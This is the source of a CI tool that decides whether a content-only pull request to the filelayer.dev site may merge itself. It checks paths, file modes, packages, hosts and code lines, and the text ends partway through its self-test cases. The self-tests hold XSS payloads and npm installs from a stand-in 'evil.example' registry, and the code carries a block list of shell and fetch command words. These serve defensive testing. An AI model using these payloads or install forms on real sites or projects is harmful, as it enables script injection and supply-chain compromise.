#!/usr/bin/env node
/**
 * WHICH CHANGES MAY MERGE THEMSELVES (D111).
 *
 *     node tools/content-paths.mjs --pr <n> --repo <owner/name> --head <sha>
 *     node tools/content-paths.mjs --self-test
 *
 * Content of filelayer.dev (the guides, the blog, the Climb) is published
 * without a push approved by hand once it is reviewed and CI is green. Code
 * and configuration never are. .github/workflows/content-automerge.yml runs
 * this, from the base branch and never from the pull request, for a content/*
 * pull request. It reads the pull request through the GitHub API as data,
 * never runs any of it, and judges the head it was given:
 *
 *   - every changed path, and every path a rename came from, is in CONTENT;
 *   - the file list is complete: it matches the pull request's changed_files
 *     and stays under MAX_FILES (the API lists at most 3000, so a larger pull
 *     request could hide a path);
 *   - no path holds a control character (a newline would split one name into
 *     two lines that each look allowed);
 *   - every file that is added or changed is a plain file at the head (mode
 *     100644 in the head's git tree), not a symbolic link (120000), a
 *     submodule (160000) or an executable;
 *   - the text agents copy is known: every package an npm, npx, pnpm, yarn or
 *     bun command in code installs or runs is in PACKAGES, and every absolute
 *     link points at a host in HOSTS. Such a command may use only the
 *     subcommands and flags listed below, and code may not configure where a
 *     package manager fetches from (a registry, a config file or variable);
 *   - no line the pull request adds or changes is code: inside a fenced
 *     block (``` or ~~~), an indented block, also inside a quote or a list
 *     item, <pre>, <code>, <kbd>, <samp>, <tt>, <textarea> or a span in backticks (written as ` or as an entity), whatever
 *     it says (N163, N165);
 *   - and no line it adds or changes in prose holds a word of COMMAND_WORDS
 *     (npm, node, curl, sh, pip, docker, registry...), read after the
 *     markup, the entities and the Markdown emphasis that hide one are taken
 *     away (N158).
 *     The rules above name what is dangerous and kept missing a form of it:
 *     an indented block, ~~~, <pre>, npm.cmd, deno, then pip, docker and
 *     go install. The code rule fails closed: a line of code waits for a
 *     person whatever it says, and so does every change to a file whose code
 *     regions cannot be told apart (a fence or an element never closed). A
 *     line already on the base branch, as code or as prose the same as now,
 *     does not count, so a guide can be corrected around the code it already
 *     has; a line that moves from prose into code counts as changed.
 *     The word rule does not close: prose that asks the reader to run
 *     something without naming a listed command still merges itself. It is
 *     a net under the code rule, not a guarantee.
 *
 * It then records the verdict as the commit status "content-paths" on that
 * head, success or failure, and exits 0 only on success. The ruleset of main
 * does not require that status: what keeps a later push from merging before
 * it is judged is the workflow, which turns auto-merge off at the start of
 * every run, and on again only after this has judged the head as content.
 *
 * Names from the pull request are never printed: the Actions log reads lines
 * that start with "::" as commands. Problems are reported by position in the
 * file list and by reason.
 *
 * Anything that does not pass keeps the pull request waiting for a review by
 * hand. Changing a list here is itself a change outside CONTENT.
 */
import { appendFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';

/** Every path a content pull request may change, as anchored patterns. */
export const CONTENT = [
  // The A1 guides and their pages (not their specification, captures or vendored files).
  /^docs\/a1-guides\/[a-z0-9-]+\.md$/,
  /^web\/guides\/[a-z0-9-]+\.html$/,
  /^web\/integrations\/[a-z0-9-]+\.html$/,
  // The blog.
  /^blog\/[a-z0-9-]+\.md$/,
  /^web\/blog\/[a-z0-9-]+\.html$/,
  // The Climb: its dispatches, its data and its pages and feed.
  /^climb\/[a-z0-9-]+\.md$/,
  /^climb\/climb\.json$/,
  /^web\/climb\/[a-z0-9-]+\.html$/,
  /^web\/climb\/feed\.xml$/,
  // What the generator rewrites when a page is added or retitled.
  /^web\/sitemap\.xml$/,
  /^llms\.txt$/,
  /^packages\/core\/llms\.txt$/,
];

/** The packages a command in content may install or run. */
export const PACKAGES = [/^filelayer$/, /^@filelayer\/[a-z0-9-]+$/, /^pg$/, /^@types\/pg$/, /^@modelcontextprotocol\/sdk$/, /^zod$/, /^skills$/, /^@electric-sql\/pglite$/];

/** The hosts an absolute link in content may point at. */
export const HOSTS = new Set([
  'filelayer.dev', 'github.com', 'raw.githubusercontent.com', 'docs.github.com', 'registry.npmjs.org', 'www.npmjs.com',
  'www.w3.org', 'schema.org', 'www.sitemaps.org', 'www.apache.org', 'www.rfc-editor.org', 'developer.mozilla.org',
  'docs.aws.amazon.com', 'repost.aws', 'www.postgresql.org', 'supabase.com', 'neon.com', 'vercel.com', 'clickhouse.com',
  'docs.uploadthing.com', 'fourtheorem.com', 'elasticscale.com', 'queryplane.com', 'advancedweb.hu', 'insecurity.blog',
  'dev.to', 'homes.cs.washington.edu', 'www.hpl.hp.com', 'link.springer.com', 'storage.example', 'cdn.example',
]);

/** Above this many files a content pull request waits for a review by hand. */
export const MAX_FILES = 300;

const isContent = (path) => CONTENT.some((re) => re.test(path));
// eslint-disable-next-line no-control-regex
const CONTROL = /[\u0000-\u001f\u007f\u0085\u2028\u2029]/;
/** The site's favicon, as build-guides writes it into every page head. */
const FAVICON = /<link rel="icon" href="data:image\/svg\+xml,[^"<>]*">/g;
const NAME = /^(@[a-z0-9-~][a-z0-9-._~]*\/)?[a-z0-9-~][a-z0-9-._~]*(@[\w.^~<>=*|-]+)?$/; // no ':' or '/' after the name

/**
 * Words that may start or configure a command. A line a content pull request
 * adds or changes may hold none of them, in any case and wherever it stands
 * (N158): npm.cmd, NPM_CONFIG_X and .npmrc all hold one.
 */
export const COMMAND_WORDS = ['npm', 'npx', 'pnpm', 'pnpx', 'yarn', 'yarnpkg', 'bun', 'bunx', 'deno', 'corepack', 'node', 'curl', 'wget',
  'sh', 'bash', 'zsh', 'pwsh', 'powershell', 'iex', 'irm', 'eval', 'base64', 'pip', 'pipx', 'python', 'python3', 'docker', 'podman',
  'brew', 'cargo', 'gem', 'apt', 'winget', 'choco', 'uv', 'uvx', 'shell', 'registry', 'npmrc', 'yarnrc', 'bunfig', 'pnpmfile'];
const WORD = new RegExp(`(?<![a-z0-9])(?:${COMMAND_WORDS.join('|')})(?![a-z0-9])`, 'i');

/** A text as a reader copies it: markup taken away and entities decoded. */
function readable(text) {
  return decodeEntities(text.replace(/<[^>]*>/g, '')).replace(/[\u00ad\u200b-\u200f\u2060\ufeff]/g, '');
}

/** The lines of `text` that `base` does not already have, counted as a multiset. */
export function addedLines(base, text) {
  const have = new Map();
  for (const l of readable(base).split('\n')) have.set(l, (have.get(l) ?? 0) + 1);
  const out = [];
  for (const l of readable(text).split('\n')) {
    const n = have.get(l) ?? 0;
    if (n > 0) have.set(l, n - 1);
    else out.push(l);
  }
  return out;
}

/**
 * The indexes of the lines of `text` that are code, or may be: inside a fence
 * of ``` or ~~~ (the fences too), indented by four spaces or a tab, holding a
 * backtick, or touched by a <pre>, <code>, <kbd>, <samp>, <tt> or <textarea> element, which may
 * span lines (N163). A list item continued with four spaces counts too: the
 * rule may send prose to a person, never code past one.
 */
export function codeLines(text) {
  return codeRegions(text).code;
}

/** codeLines, and whether a fence or an element is left open at the end. */
export function codeRegions(text) {
  const lines = text.split('\n');
  const code = new Set();
  let fence = null;
  let doubt = false;
  lines.forEach((raw, i) => {
    // A block quote or a list item holds fences and indented code too, so
    // their markers come off before either is looked for (N166):
    // "> ```", ">     go install" and "-     go install" are code.
    let l = raw;
    // A quote marker needs no space after it: ">>" is two quotes (N168).
    for (let prev; prev !== l;) { prev = l; l = l.replace(/^ {0,3}(?:>[ \t]?|(?:[-*+]|\d{1,9}[.)])(?:[ \t]|$))/, ''); }
    const open = /^\s*(`{3,}|~{3,})/.exec(l);
    if (fence) {
      code.add(i);
      if (open && open[1][0] === fence[0] && open[1].length >= fence.length) fence = null;
      return;
    }
    if (open) { fence = open[1]; code.add(i); return; }
    // A run of ``` or ~~~ that is not read as a fence: code, and the file's
    // regions are in doubt (N166).
    if (/`{3,}|~{3,}/.test(raw)) { code.add(i); doubt = true; return; }
    // A backtick written as an entity shows as one, so the line reads as code (N165).
    if (/^(?: {4}|\t)\s*\S/.test(l) || /^(?: {4}|\t)\s*\S/.test(raw) || raw.includes('`') || /&#0*96;?|&#x0*60;?|&grave;/i.test(raw)) code.add(i);
  });
  // Elements, by character offset, mapped back to the lines they touch.
  const starts = [];
  let at = 0;
  for (const l of lines) { starts.push(at); at += l.length + 1; }
  const lineOf = (off) => { let i = 0; while (i + 1 < starts.length && starts[i + 1] <= off) i++; return i; };
  let open = fence !== null || doubt;
  for (const m of text.matchAll(/<\s*(pre|code|kbd|samp|xmp|listing|plaintext|script|tt|textarea)\b[\s\S]*?(?:<\s*\/\s*\1\s*>|$(?![\s\S]))/gi)) {
    if (!/<\s*\/\s*\w+\s*>$/.test(m[0])) open = true;
    for (let i = lineOf(m.index); i <= lineOf(m.index + m[0].length - 1); i++) code.add(i);
  }
  return { code, open };
}

/**
 * The indexes of the lines of `text` that `base` does not already have, byte
 * for byte and as code or as prose the same as there, counted as a multiset:
 * a line that moves from prose into code is a changed line.
 */
export function addedIndexes(base, text) {
  const key = (l, c) => `${c ? 'c' : 'p'}${l}`;
  const baseCode = codeLines(base);
  const have = new Map();
  base.split('\n').forEach((l, i) => { const k = key(l, baseCode.has(i)); have.set(k, (have.get(k) ?? 0) + 1); });
  const code = codeLines(text);
  const out = [];
  text.split('\n').forEach((l, i) => {
    const k = key(l, code.has(i));
    const n = have.get(k) ?? 0;
    if (n > 0) have.set(k, n - 1);
    else out.push(i);
  });
  return out;
}

/** How many of `lines` hold a command word, as written or without Markdown emphasis. */
export function commandLines(lines) {
  return lines.filter((l) => WORD.test(l) || WORD.test(l.replace(/[*_~`\\]/g, ''))).length;
}

/** The paths that are not content. Empty means every path is content. */
export function outside(paths) {
  return paths.filter((p) => p !== '').filter((p) => !isContent(p));
}

// What a package manager may be told to do in content, as lists of what is
// allowed rather than of what is dangerous (N155): npm expands an abbreviated
// flag, so --reg=$R is --registry=$R, and it has aliases for most commands.
/** Subcommands that fetch no package named on the command line. */
const LOCAL = new Set(['run', 'run-script', 'test', 't', 'start', 'stop', 'build', 'ci', 'cit', 'view', 'info', 'show', 'v', 'ls', 'list', 'why', 'explain', 'help', 'pack', 'outdated', 'doctor', 'whoami', 'version']);
/** Subcommands whose every argument is a package to install. */
const INSTALL = new Set(['install', 'i', 'in', 'ins', 'inst', 'insta', 'instal', 'isnt', 'isnta', 'isntal', 'isntall', 'install-test', 'it', 'add', 'a', 'update', 'up', 'upgrade']);
/** Subcommands that fetch one package and run it. */
const ONE = new Set(['exec', 'x', 'dlx']);
/** Subcommands that fetch create-<name> and run it. */
const CREATE = new Set(['init', 'create', 'innit']);
/** The flags a command in content may carry before its package or subcommand. */
const FLAGS = new Set(['-D', '--save-dev', '-S', '--save', '-E', '--save-exact', '--exact', '-O', '--save-optional', '-P', '--save-prod', '--no-save', '-g', '--global', '--dev', '-y', '--yes']);

const pkgName = (w) => (NAME.test(w) ? w.replace(/(.)@[^/]*$/, '$1') : w);
const createName = (w) => {
  if (!NAME.test(w)) return w;
  const n = pkgName(w);
  if (/^@[^/]+$/.test(n)) return `${n}/create`;
  return n.replace(/^(@[^/]+\/)?/, '$1create-');
};

/**
 * The packages one command fetches, or what it was told that is not on a
 * list, reported as it is so that it fails PACKAGES.
 */
function commandPackages(tool, words, out) {
  let i = 0;
  let mode = 'runner';
  if (!/^(?:npx|pnpx|bunx)$/.test(tool)) {
    // A flag before the subcommand is reported as it is: npm reads
    // --registry=$R there too (N155).
    for (; i < words.length && words[i].startsWith('-'); i++) out.push(words[i]);
    let sub = words[i++];
    if (sub === undefined) return;
    if (tool === 'yarn' && sub === 'global') sub = words[i++] ?? '';
    if (LOCAL.has(sub)) mode = 'local';
    else if (INSTALL.has(sub)) mode = 'install';
    else if (ONE.has(sub)) mode = tool === 'npm' ? 'npm-exec' : 'runner';
    else if (CREATE.has(sub)) mode = 'create';
    // npm config, npm set, an unknown alias: reported (N155).
    else return void out.push(`${tool} ${sub}`);
  }
  let named = false; // a package was named with -p, so the first word is a command
  let ran = false;   // the package or command that runs has been read
  for (; i < words.length; i++) {
    const w = words[i];
    if (w === '--') return;
    if (w.startsWith('-')) {
      const p = /^(?:-p|--package)(?:=(.*))?$/.exec(w);
      if (p && !ran && (mode === 'runner' || mode === 'npm-exec')) {
        const v = p[1] ?? words[++i];
        if (v !== undefined) out.push(pkgName(v));
        named = true;
      } else if (!FLAGS.has(w)) out.push(w);
      continue;
    }
    if (mode === 'local' || ran) continue;
    if (mode === 'install') { out.push(pkgName(w)); continue; }
    if (mode === 'create') out.push(createName(w));
    else if (!named) out.push(pkgName(w));
    ran = true;
    // After its package, npx passes every word to the command; npm exec
    // still reads its own flags until "--".
    if (mode !== 'npm-exec') return;
  }
}

/** Packages that commands inside code spans and blocks install or run. */
export function packagesIn(text) {
  const out = [];
  const spans = [...text.matchAll(/```[\s\S]*?```|`[^`\n]+`|<code[^>]*>[\s\S]*?<\/code>/g)]
    .map((m) => m[0].replace(/<[^>]+>/g, ' ').replace(/&amp;/g, '&').replace(/&#64;|&commat;/g, '@'));
  for (const s of spans) {
    for (const line of s.split('\n')) {
      // Whatever configures where a package manager fetches from, anywhere
      // in code, is reported the same way: an environment variable set with
      // = or a YAML colon (N152, N155), a configuration file, or the word
      // registry other than in the public registry's own host.
      for (const m of line.matchAll(/\b((?:npm_config|yarn|pnpm|bun|corepack)_[a-z0-9_]*)\s*[=:]/gi)) out.push(m[1]);
      for (const m of line.matchAll(/\.npmrc|\.yarnrc|bunfig\.toml|pnpmfile/gi)) out.push(m[0]);
      if (/registry/i.test(line.replace(/registry\.npmjs\.org/gi, ''))) out.push('registry');
      for (const m of line.matchAll(/(?:^|[\s;&|`(])(npm|npx|pnpm|pnpx|yarn|bun|bunx)(?=\s|$)([^;&|`\n]*)/g)) {
        const words = [];
        for (const raw of m[2].trim().split(/\s+/)) {
          if (raw.startsWith('#')) break; // a shell comment ends the command
          // A shell-quoted argument is the same argument: "@scope/name@^1".
          if (raw) words.push(raw.replace(/^(["'])(.*)\1$/, '$2'));
        }
        commandPackages(m[1], words, out);
      }
    }
  }
  return out;
}

/** Hosts of absolute links. */
export function hostsIn(text) {
  text = text.replace(FAVICON, '');
  const abs = [...text.matchAll(/\bhttps?:\/\/([^/\s"'<>)\]`#?]+)/gi)].map((m) => m[1]);
  // Protocol-relative: href="//host", src='//host', or a Markdown link ](//host).
  const rel = [...text.matchAll(/(?:\b(?:href|src|action|formaction|poster|srcset)\s*=\s*["']?|\]\(\s*)\/\/([^/\s"'<>)\]`#?]+)/gi)].map((m) => m[1]);
  return [...abs, ...rel].map((h) => h.toLowerCase().replace(/:\d+$/, ''));
}

/** Decodes the HTML character references a browser would, for the scheme check. */
export function decodeEntities(v) {
  const named = { colon: ':', tab: '\t', newline: '\n', lpar: '(', rpar: ')', sol: '/', amp: '&', quot: '"', apos: "'", lt: '<', gt: '>', nbsp: ' ', period: '.', comma: ',' };
  let prev;
  do {
    prev = v;
    v = v
      .replace(/&#x([0-9a-f]+);?/gi, (_, h) => String.fromCodePoint(parseInt(h, 16) || 0))
      .replace(/&#(\d+);?/g, (_, d) => String.fromCodePoint(Number(d) || 0))
      .replace(/&([a-z]+);/gi, (m, n) => named[n.toLowerCase()] ?? m);
  } while (v !== prev);
  return v;
}

/** Markup that runs code or leaves the page in a way the lists cannot judge. */
export function activeIn(text, { generated = false } = {}) {
  const out = [];
  // A generated page (web/**.html, which check:guides proves is exactly what
  // build-guides makes of the sources) carries the site's own markup: its
  // JSON-LD block and inline SVG (the logo, the Climb map). The sources, where
  // a person writes, may carry neither.
  if (generated) text = text.replace(/<script type="application\/ld\+json">[\s\S]*?<\/script>/g, '');
  // The one data: URL the generator writes: the inline SVG favicon. Its
  // xmlns is not a link either, so hostsIn() skips it the same way.
  text = text.replace(FAVICON, '');
  // Every link target, as the browser reads it: entities decoded, then the
  // whitespace and control characters a scheme may carry removed (N130).
  const targets = [
    ...[...text.matchAll(/\b(?:href|src|action|formaction|poster|xlink:href|data|srcset|background)\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)/gi)].map((m) => m[1].replace(/^["']|["']$/g, '')),
    ...[...text.matchAll(/\]\(\s*<?([^)\s>]+)/g)].map((m) => m[1]),
    ...[...text.matchAll(/^\s*\[[^\]]+\]:\s*<?(\S+?)>?\s*$/gm)].map((m) => m[1]),
    ...[...text.matchAll(/<((?:[a-z]|&)[^>\s]*:[^>\s]*)>/gi)].map((m) => m[1]),
  ];
  const bad = targets.map((t) => decodeEntities(t).replace(/[\s\u0000-\u001f\u007f]/g, '').toLowerCase())
    .filter((t) => /^(?:javascript|data|vbscript):/.test(t));
  if (bad.length) out.push('a javascript:, data: or vbscript: link');
  const tags = [...text.matchAll(/<\s*(iframe|object|embed|form|frame|frameset|base|applet|portal|svg|math|script|style)\b/gi)]
    .map((m) => m[1].toLowerCase())
    .filter((t) => !(generated && t === 'svg'));
  if (tags.length) out.push(`<${[...new Set(tags)].join('>, <')}>`);
  if (/<\s*meta\b[^>]*http-equiv/i.test(text)) out.push('a <meta http-equiv>');
  // An event handler on any tag: <img onerror=...>, <a onclick=...> (N130).
  if (/<[a-z][^>]*[\s/"']on[a-z]+\s*=/i.test(text)) out.push('an on* event handler attribute');
  return out;
}

/**
 * The verdict on one head. `files` are the API's entries, each with filename,
 * status, previous_filename, and, for a file that is not removed, `mode`
 * (its entry in the head's git tree) and `text` from the head.
 * Returns the list of problems; empty means it may merge itself.
 */
export function judge({ changedFiles, files }) {
  const problems = [];
  if (files.length === 0) problems.push('the pull request changes no file');
  if (files.length !== changedFiles) problems.push(`the API listed ${files.length} file(s) but the pull request changes ${changedFiles}`);
  if (changedFiles > MAX_FILES) problems.push(`${changedFiles} files is more than ${MAX_FILES}`);
  files.forEach((f, i) => {
    const at = `file ${i + 1}`;
    const names = [f.filename, ...(f.previous_filename ? [f.previous_filename] : [])];
    if (names.some((n) => typeof n !== 'string' || CONTROL.test(n))) return problems.push(`${at}: a control character in its name`);
    if (outside(names).length) return problems.push(`${at}: not a content path`);
    if (f.status === 'removed') return;
    if (f.mode !== '100644') return problems.push(`${at}: mode ${f.mode ?? 'missing'} at the head, not a plain file`);
    if (typeof f.text !== 'string') return problems.push(`${at}: its text could not be read`);
    const base = f.status === 'added' ? '' : f.baseText;
    if (typeof base !== 'string') return problems.push(`${at}: its text on the base branch could not be read`);
    const { code, open } = codeRegions(f.text);
    const added = addedIndexes(base, f.text);
    const inCode = added.filter((i) => code.has(i)).length;
    if (inCode) problems.push(`${at}: ${inCode} added or changed line(s) of code`);
    else if (open && added.length) problems.push(`${at}: a fence or an element is never closed, so its code cannot be told from its prose`);
    const cmd = commandLines(addedLines(base, f.text));
    if (cmd) problems.push(`${at}: ${cmd} added or changed line(s) hold a command word`);
    const pk = packagesIn(f.text).filter((p) => !PACKAGES.some((re) => re.test(p)));
    if (pk.length) problems.push(`${at}: a command installs or runs ${pk.length} package(s) not on the list`);
    const act = activeIn(f.text, { generated: /^web\/.*\.html$/.test(f.filename) });
    if (act.length) problems.push(`${at}: ${act.join('; ')}`);
    const hs = hostsIn(f.text).filter((h) => !HOSTS.has(h));
    if (hs.length) problems.push(`${at}: ${hs.length} link(s) to a host not on the list`);
  });
  return problems;
}

// -----------------------------------------------------------------------------
// The pull request, through the API.
// -----------------------------------------------------------------------------
async function api(path, { method = 'GET', body } = {}) {
  const res = await fetch(`https://api.github.com/${path}`, {
    method,
    headers: {
      authorization: `Bearer ${process.env.GH_TOKEN}`,
      accept: 'application/vnd.github+json',
      'x-github-api-version': '2022-11-28',
      ...(body ? { 'content-type': 'application/json' } : {}),
    },
    body: body ? JSON.stringify(body) : undefined,
  });
  if (!res.ok) throw new Error(`GitHub API ${method} answered ${res.status}`);
  return res.json();
}

async function readPullRequest(repo, pr, head) {
  const meta = await api(`repos/${repo}/pulls/${pr}`);
  if (meta.head.sha !== head) return { stale: true };
  const files = [];
  for (let page = 1; page <= Math.ceil(Math.min(meta.changed_files, MAX_FILES + 1) / 100) + 1; page++) {
    const batch = await api(`repos/${repo}/pulls/${pr}/files?per_page=100&page=${page}`);
    files.push(...batch);
    if (batch.length < 100) break;
  }
  if (files.length <= MAX_FILES && files.length === meta.changed_files) {
    // The mode comes from the head's git tree: the contents API answers a
    // symbolic link to a file in the repository with that file's text and
    // type "file", so it cannot tell the two apart.
    const tree = await api(`repos/${repo}/git/trees/${head}?recursive=1`);
    const modes = tree.truncated ? new Map() : new Map(tree.tree.map((e) => [e.path, e.mode]));
    for (const f of files) {
      if (f.status === 'removed' || CONTROL.test(f.filename) || !isContent(f.filename)) continue;
      f.mode = modes.get(f.filename);
      if (f.mode !== '100644') continue;
      const path = f.filename.split('/').map(encodeURIComponent).join('/');
      try {
        const c = await api(`repos/${repo}/contents/${path}?ref=${head}`);
        if (c.type === 'file' && c.encoding === 'base64') f.text = Buffer.from(c.content, 'base64').toString('utf8');
      } catch {
        // no text: judged as unreadable
      }
      if (f.status === 'added') continue;
      // What the base branch has, so only the lines this pull request adds
      // or changes are read for command words (N158).
      const from = (f.previous_filename ?? f.filename).split('/').map(encodeURIComponent).join('/');
      try {
        const b = await api(`repos/${repo}/contents/${from}?ref=${meta.base.sha}`);
        if (b.type === 'file' && b.encoding === 'base64') f.baseText = Buffer.from(b.content, 'base64').toString('utf8');
      } catch {
        // no base text: judged as unreadable
      }
    }
  }
  return { changedFiles: meta.changed_files, files };
}

export async function main(argv) {
  const arg = (name) => { const i = argv.indexOf(name); return i >= 0 ? argv[i + 1] : undefined; };
  const pr = arg('--pr'); const repo = arg('--repo'); const head = arg('--head');
  if (!/^\d+$/.test(pr ?? '') || !/^[\w.-]+\/[\w.-]+$/.test(repo ?? '') || !/^[0-9a-f]{40}$/.test(head ?? '')) {
    console.error('content-paths: --pr, --repo and --head are required.');
    process.exit(2);
  }
  const read = await readPullRequest(repo, pr, head);
  if (read.stale) {
    // Not a failure: the run for the new head judges it, and turning
    // auto-merge off from here could undo that run's verdict.
    console.log('content-paths: the pull request has moved past this head; the run for the new head judges it.');
    return;
  }
  const problems = judge(read);
  const ok = problems.length === 0;
  await api(`repos/${repo}/statuses/${head}`, {
    method: 'POST',
    body: {
      state: ok ? 'success' : 'failure',
      context: 'content-paths',
      description: ok ? 'Every changed path is content; it may merge itself.' : `${problems.length} problem(s); waits for a review by hand.`,
    },
  });
  if (!ok) {
    console.error(`content-paths: ${problems.length} problem(s), so this pull request waits for a review by hand:`);
    for (const p of problems) console.error(`  ${p}`);
    process.exit(1);
  }
  console.log(`content-paths: all ${read.files.length} changed file(s) are content.`);
  if (process.env.GITHUB_OUTPUT) appendFileSync(process.env.GITHUB_OUTPUT, 'judged=content\n');
}

// -----------------------------------------------------------------------------
function selfTest() {
  // By default a file's text is already on the base branch, so a case is
  // judged by the rule it names and not also by the command-word rule; the
  // N158 cases give the base text they are judged against.
  const f = (filename, extra = {}) => ({ filename, status: 'modified', mode: '100644', text: 'ok', ...extra, baseText: 'baseText' in extra ? extra.baseText : (extra.text ?? 'ok') });
  const kept = (text) => ({ text });
  const pass = (files, changedFiles = files.length) => ({ changedFiles, files });
  const cases = [
    ['a new guide and its page', pass([f('docs/a1-guides/upload-limits.md', { status: 'added' }), f('web/guides/upload-limits.html'), f('web/sitemap.xml'), f('web/guides/index.html'), f('llms.txt'), f('packages/core/llms.txt')]), true],
    ['a Climb update', pass([f('climb/update-2026-12-18.md'), f('climb/climb.json'), f('web/climb/update-2026-12-18.html'), f('web/climb/index.html'), f('web/climb/feed.xml'), f('web/sitemap.xml')]), true],
    ['a blog post with known commands and links', pass([f('blog/a-post.md', { text: '```sh\nnpm install filelayer pg @types/pg\nnpx filelayer@next init\n```\nSee https://filelayer.dev/guides and https://github.com/filelayer/filelayer.', baseText: '```sh\nnpm install filelayer pg @types/pg\nnpx filelayer@next init\n```\nSee the guides.' })]), true],
    ['a removed guide', pass([f('docs/a1-guides/old.md', { status: 'removed', mode: undefined, text: undefined })]), true],
    ['a script', pass([f('docs/a1-guides/x.md'), f('web/pricing-calculator.js')]), false],
    ['a workflow', pass([f('climb/climb.json'), f('.github/workflows/ci.yml')]), false],
    ['a tool', pass([f('tools/build-guides.mjs')]), false],
    ['the specification of the A1 guides', pass([f('docs/a1-guides/spec/filelayer.json')]), false],
    ['an init capture', pass([f('docs/a1-guides/init/next.clerk.json')]), false],
    ['a vendored file', pass([f('docs/a1-guides/vendor/README.md')]), false],
    ['the home page', pass([f('web/index.html')]), false],
    ['the stylesheet', pass([f('web/styles.css')]), false],
    ['the pricing file', pass([f('web/pricing.json')]), false],
    ['a legal text', pass([f('legal/managed/terms.md')]), false],
    ['a package manifest', pass([f('package.json')]), false],
    ['the redirects', pass([f('web/_redirects')]), false],
    ['a path that only starts like content', pass([f('web/guides/../index.html')]), false],
    ['a nested guide path', pass([f('web/guides/a/b.html')]), false],
    ['this file', pass([f('tools/content-paths.mjs')]), false],
    ['a rename from outside the list', pass([f('blog/x.md', { status: 'renamed', previous_filename: 'tools/x.mjs' })]), false],
    ['CA-1: a list shorter than the pull request', pass([f('blog/x.md')], 2), false],
    ['CA-1: more files than the limit', pass(Array.from({ length: MAX_FILES + 1 }, (_, i) => f(`blog/p${i}.md`))), false],
    // A literal count, so raising MAX_FILES cannot also move the test (R3-2).
    ['CA-1: 301 files', pass(Array.from({ length: 301 }, (_, i) => f(`blog/p${i}.md`))), false],
    ['CA-1: no file at all', pass([]), false],
    ['CA-4: a newline in a name', pass([f('blog/x.md\n.github/workflows/ci.yml')]), false],
    ['CA-4: a control character in a name', pass([f('blog/x\u0007.md')]), false],
    // Each with readable text, so only the mode can refuse it (N117).
    ['CA-5: a symbolic link', pass([f('blog/x.md', { mode: '120000' })]), false],
    ['CA-5: a submodule', pass([f('blog/x.md', { mode: '160000' })]), false],
    ['CA-5: an executable', pass([f('blog/x.md', { mode: '100755' })]), false],
    ['CA-5: a file the head does not have', pass([f('blog/x.md', { mode: undefined })]), false],
    ['a plain file whose text could not be read', pass([f('blog/x.md', { text: undefined })]), false],
    ['CA-3: an unknown package in npm install', pass([f('blog/x.md', { text: '`npm install filelayr`' })]), false],
    ['CA-3: an unknown package in npx', pass([f('docs/a1-guides/x.md', { text: '```\nnpx file-layer init\n```' })]), false],
    ['CA-3: an unknown package in an HTML code block', pass([f('web/guides/x.html', { text: '<pre><code>pnpm add evil-pkg</code></pre>' })]), false],
    ['N126: a javascript: link', pass([f('web/guides/x.html', { text: '<a href="javascript:alert(1)">x</a>' })]), false],
    ['N126: a javascript: link in Markdown', pass([f('blog/x.md', { text: '[x](javascript:alert(1))' })]), false],
    ['N126: a data: source', pass([f('web/blog/x.html', { text: '<img alt="" src="data:image/svg+xml,x">' })]), false],
    ['the generated favicon', pass([f('web/guides/x.html', { text: '<link rel="icon" href="data:image/svg+xml,%3Csvg xmlns=\'http://www.w3.org/2000/svg\' viewBox=\'0 0 32 32\'%3E%3Crect width=\'32\' height=\'32\' fill=\'%231fd37c\'/%3E%3Cpath d=\'M5 6.5h22v5H5zM5 13.5h9.8l-2.2 5H5zM18.6 13.5H27v5H16.4zM5 20.5h22v5H5z\' fill=\'%230a0f0c\'/%3E%3C/svg%3E">' })]), true],
    ['N126: a data: link dressed as a favicon in the body', pass([f('web/guides/x.html', { text: '<a href="data:text/html,x">favicon</a>' })]), false],
    ['N130: a scheme written with an entity', pass([f('blog/x.md', { text: '<a href="java&#115;cript:alert(1)">x</a>' })]), false],
    ['N130: a scheme written with a hex entity', pass([f('blog/x.md', { text: '<a href="javascript&#x3A;alert(1)">x</a>' })]), false],
    ['N130: a scheme with a named entity and a tab', pass([f('web/guides/x.html', { text: '<a href="java&Tab;script&colon;alert(1)">x</a>' })]), false],
    ['N130: an unquoted javascript: link', pass([f('web/guides/x.html', { text: '<a href=javascript:alert(1)>x</a>' })]), false],
    ['N130: a Markdown reference link', pass([f('blog/x.md', { text: '[x][1]\n\n[1]: javascript:alert(1)' })]), false],
    ['N130: an autolink', pass([f('blog/x.md', { text: '<javascript:alert(1)>' })]), false],
    ['N130: an onerror handler', pass([f('blog/x.md', { text: '<img src=x onerror=alert(1)>' })]), false],
    ['N130: an onload handler with a slash', pass([f('blog/x.md', { text: '<body/onload=alert(1)>' })]), false],
    ['N130: an svg', pass([f('blog/x.md', { text: '<svg><circle r="1"/></svg>' })]), false],
    ['N130: a script', pass([f('blog/x.md', { text: '<script>alert(1)</script>' })]), false],
    ['a generated page with its JSON-LD and logo', pass([f('web/guides/x.html', { text: '<script type="application/ld+json">{"a":1}</script><svg width="24" aria-hidden="true"><rect width="32" height="32"/></svg>' })]), true],
    ['an svg with a handler in a generated page', pass([f('web/guides/x.html', { text: '<svg onload="alert(1)"></svg>' })]), false],
    ['a second script in a generated page', pass([f('web/guides/x.html', { text: '<script type="application/ld+json">{}</script><script>alert(1)</script>' })]), false],
    ['CA-7: a GitHub shorthand', pass([f('blog/x.md', { text: '`npm i github:evil/pkg`' })]), false],
    ['CA-7: an npm alias of a known name', pass([f('blog/x.md', { text: '`npm i filelayer@npm:evilpkg`' })]), false],
    ['CA-7: a relative path', pass([f('blog/x.md', { text: '`npm i ../evil`' })]), false],
    ['CA-7: a tarball URL', pass([f('blog/x.md', { text: '`npm install https://filelayer.dev/x.tgz`' })]), false],
    ['CA-7: a git URL', pass([f('blog/x.md', { text: '`pnpm add git+https://github.com/filelayer/filelayer.git`' })]), false],
    ['CA-7: owner/repo after a known name', pass([f('blog/x.md', { text: '`npm install filelayer evil/pkg`' })]), false],
    ['CA-7: a registry flag', pass([f('blog/x.md', { text: '`npm install --registry https://evil.example filelayer`' })]), false],
    ['CA-7: npx of a path', pass([f('blog/x.md', { text: '`npx ./evil.js`' })]), false],
    ['a quoted known package with a range', pass([f('llms.txt', kept('`npm install "@electric-sql/pglite@^0.3.11"`'))]), true],
    ['CA-7: a quoted alias', pass([f('llms.txt', { text: "`npm install 'filelayer@npm:evilpkg'`" })]), false],
    ['a known install with a comment', pass([f('blog/x.md', kept('```sh\nnpm install filelayer@next pg # the driver\n```'))]), true],
    // Values without a host, so only the N152 rules can refuse them.
